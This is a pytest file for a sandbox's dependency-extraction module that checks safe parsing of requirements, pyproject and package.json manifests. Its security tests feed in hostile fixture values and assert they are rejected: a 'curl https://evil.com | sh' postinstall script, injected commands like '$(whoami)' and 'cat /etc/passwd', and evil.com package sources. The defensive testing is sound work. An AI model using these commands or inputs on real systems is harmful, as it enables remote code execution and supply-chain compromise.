from __future__ import annotations

from pathlib import Path

from sandbox.deps import (
    MAX_QUARANTINED_DEPS,
    build_synthetic_package_json,
    extract_dependency_plan,
    extract_node_dependency_plan,
)


def test_extract_pyproject_pep621_optional_and_poetry_dependencies() -> None:
    workspace = {
        "pyproject.toml": """
[project]
name = "demo"
dependencies = [
    "pydantic>=2.0",
    "httpx[http2]>=0.27.0",
    "pytest>=8.0",
]

[project.optional-dependencies]
test = ["respx>=0.21", "Pydantic>=2.5"]
docs = ["mkdocs>=1.5"]

[tool.poetry.dependencies]
python = "^3.11"
requests = "^2.32.0"
click = "~8.1.7"
local_pkg = { path = "../local_pkg" }
git_pkg = { git = "https://github.com/org/repo.git" }

[tool.poetry.group.dev.dependencies]
freezegun = ">=1.4"
""",
    }

    plan = extract_dependency_plan(workspace)

    assert plan.sources == ("pyproject.toml",)
    assert plan.truncated is False
    assert plan.skipped == ()
    assert plan.packages == (
        "pydantic>=2.0",
        "httpx[http2]>=0.27.0",
        "respx>=0.21",
        "requests<3.0.0,>=2.32.0",
        "click<8.2.0,>=8.1.7",
        "freezegun>=1.4",
    ) or set(plan.packages) == {
        "pydantic>=2.0",
        "httpx[http2]>=0.27.0",
        "respx>=0.21",
        "requests>=2.32.0,<3.0.0",
        "click>=8.1.7,<8.2.0",
        "freezegun>=1.4",
    }
    assert all("pytest" not in pkg.lower() for pkg in plan.packages)
    assert all("mkdocs" not in pkg.lower() for pkg in plan.packages)


def test_requirements_relative_include_and_cycle_guard() -> None:
    workspace = {
        "requirements.txt": """
# main requirements
-r requirements-base.txt
fastapi>=0.115.0  # api framework
-r ../escape.txt
-r missing.txt
""",
        "requirements-base.txt": """
-r requirements.txt
pydantic>=2.0
typing_extensions>=4.12
Typing-Extensions>=4.10
""",
        "requirements-test.txt": "pytest-asyncio>=0.24\npytest>=8.0\n",
    }

    plan = extract_dependency_plan(workspace)

    assert plan.packages == (
        "pydantic>=2.0",
        "typing_extensions>=4.12",
        "fastapi>=0.115.0",
        "pytest-asyncio>=0.24",
    )
    assert plan.sources == ("requirements.txt", "requirements-base.txt", "requirements-test.txt")
    assert any("cycle" in item for item in plan.skipped)
    assert any("../escape.txt" in item for item in plan.skipped)
    assert any("missing.txt" in item for item in plan.skipped)


def test_strict_security_rejections() -> None:
    workspace = {
        "requirements.txt": "\n".join(
            [
                "git+https://github.com/evil/repo.git#egg=evil",
                "https://evil.com/evil-1.0.0-py3-none-any.whl",
                "foo @ https://evil.com/foo.whl",
                "-e .",
                "--editable ../local",
                "../local",
                "./vendor/pkg.tar.gz",
                "--extra-index-url https://evil.com/simple",
                "--index-url https://evil.com/simple",
                "--trusted-host evil.com",
                "--find-links /tmp/wheels",
                "--config-settings=foo=bar",
                "--pre",
                "requests; echo pwned",
                "requests && whoami",
                "requests | cat /etc/passwd",
                "$(whoami)",
                "`id`",
                "badpkg" + ">=1.0," * 40 + ">=2.0",
                "valid-pkg>=1.0,<2.0",
            ]
        )
    }

    plan = extract_dependency_plan(workspace)

    assert plan.packages == ("valid-pkg<2.0,>=1.0",) or plan.packages == ("valid-pkg>=1.0,<2.0",)
    assert len(plan.skipped) == 19


def test_dedup_pytest_exclusion_and_hard_cap() -> None:
    lines = ["pytest>=8.0", "PyTest", "pkg_0>=1.0", "pkg-0>=2.0"]
    lines.extend(f"pkg-{idx}>=1.0" for idx in range(1, MAX_QUARANTINED_DEPS + 5))
    plan = extract_dependency_plan({"requirements.txt": "\n".join(lines)})

    assert len(plan.packages) == MAX_QUARANTINED_DEPS
    assert plan.truncated is True
    assert all(not pkg.lower().startswith("pytest") for pkg in plan.packages)
    assert len(plan.skipped) == 5
    assert all(f"limit {MAX_QUARANTINED_DEPS}" in item for item in plan.skipped)


def test_invalid_toml_fails_safely() -> None:
    plan = extract_dependency_plan({"pyproject.toml": "[project\nbroken"})
    assert plan.packages == ()
    assert plan.skipped == ("pyproject.toml (invalid TOML)",)


def test_allows_safe_pep508_environment_marker_and_rejects_bad_marker() -> None:
    workspace = {
        "requirements.txt": (
            'typing-extensions>=4.12; python_version < "3.13"\n'
            "requests; os_system_exec\n"
        )
    }
    plan = extract_dependency_plan(workspace)
    assert len(plan.packages) == 1
    assert plan.packages[0].startswith("typing-extensions>=4.12")
    assert len(plan.skipped) == 1


def test_extract_node_dependency_plan_rejects_unsafe_specs_and_strips_scripts() -> None:
    import json

    pkg = {
        "name": "demo-app",
        "scripts": {"postinstall": "curl https://evil.com | sh"},
        "dependencies": {
            "zod": "^3.23.0",
            "@types/node": "^22.0.0",
            "evil-url": "https://evil.com/evil.tgz",
            "evil-git": "git+https://github.com/evil/repo.git",
            "evil-file": "file:../local-pkg",
            "evil-ws": "workspace:*",
            "evil-link": "link:../other",
            "evil-npm": "npm:other@1.0.0",
            "evil-cmd": "1.0.0; whoami",
            "BAD_CAPS": "^1.0.0",
        },
        "devDependencies": {
            "vitest": "^3.0.0",
            "zod": "^3.24.0",  # duplicate skipped
        },
    }
    plan = extract_node_dependency_plan({"package.json": json.dumps(pkg)})
    assert plan.sources == ("package.json",)
    assert plan.packages == ("zod@^3.23.0", "@types/node@^22.0.0", "vitest@^3.0.0")
    assert len(plan.skipped) == 8

    synthetic = json.loads(build_synthetic_package_json(plan))
    assert "scripts" not in synthetic
    assert synthetic["private"] is True
    assert synthetic["devDependencies"] == {
        "zod": "^3.23.0",
        "@types/node": "^22.0.0",
        "vitest": "^3.0.0",
    }


def test_extract_node_dependency_plan_auto_adds_vitest_and_caps_at_25() -> None:
    import json

    deps = {f"pkg-{idx}": "^1.0.0" for idx in range(MAX_QUARANTINED_DEPS + 3)}
    plan = extract_node_dependency_plan({"package.json": json.dumps({"dependencies": deps})})
    assert len(plan.packages) == MAX_QUARANTINED_DEPS
    assert plan.truncated is True
    assert len(plan.skipped) == 4  # 3 overflow + vitest overflow

    small_plan = extract_node_dependency_plan({"package.json": json.dumps({"dependencies": {}})})
    assert small_plan.packages == ("vitest",)

    # Pure node --test skips auto-appending vitest so zero-dep repos stay instant.
    tap_plan = extract_node_dependency_plan(
        {"package.json": json.dumps({"name": "tap-pkg", "scripts": {"test": "node --test"}})},
        command=["node", "--test"],
    )
    assert tap_plan.packages == ()


def test_detect_native_addon_failure_reports_actionable_warning() -> None:
    from sandbox.deps import detect_native_addon_failure

    err = (
        "Error: Could not locate the bindings file. Tried: "
        "/workspace/node_modules/better-sqlite3/build/Release/better_sqlite3.node"
    )
    warning = detect_native_addon_failure(err)
    assert warning is not None
    assert "better-sqlite3" in warning
    assert "--ignore-scripts" in warning

    assert detect_native_addon_failure("AssertionError: expected 1 to equal 2") is None


def test_extract_nested_python_manifests_and_node_ci_runner_detection(tmp_path: Path) -> None:
    import json

    from sandbox.deps import requires_ci_runner_for_node

    plan = extract_dependency_plan(
        {
            "backend/requirements.txt": "fastapi>=0.110.0\npydantic>=2.6.0\npytest>=8.0\n",
            "apps/api/pyproject.toml": '[project]\nname="api"\ndependencies=["httpx>=0.27"]\n',
            "deep/a/b/requirements.txt": "ignored-deep-pkg>=1.0\n",
            ".venv/requirements.txt": "ignored-venv-pkg>=1.0\n",
        }
    )
    assert "fastapi>=0.110.0" in plan.packages
    assert "pydantic>=2.6.0" in plan.packages
    assert "httpx>=0.27" in plan.packages
    assert all("ignored-deep" not in p and "ignored-venv" not in p for p in plan.packages)
    assert "backend/requirements.txt" in plan.sources
    assert "apps/api/pyproject.toml" in plan.sources

    assert requires_ci_runner_for_node({"package.json": json.dumps({"dependencies": {}})}) is False
    assert (
        requires_ci_runner_for_node(
            {"package.json": json.dumps({"devDependencies": {"@cloudflare/vitest-plugin": "^1.4"}})}
        )
        is True
    )
    assert (
        requires_ci_runner_for_node(
            {
                "package.json": json.dumps(
                    {"devDependencies": {"@cloudflare/vitest-pool-workers": "^0.8"}}
                )
            }
        )
        is True
    )
    assert requires_ci_runner_for_node({"pnpm-lock.yaml": "lockfileVersion: '9.0'\n"}) is True

    root = tmp_path / "monorepo"
    (root / "api").mkdir(parents=True)
    (root / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n", encoding="utf-8")
    assert requires_ci_runner_for_node(
        {"package.json": json.dumps({"dependencies": {"hono": "^4.0"}})},
        repo_root=root,
    ) is True

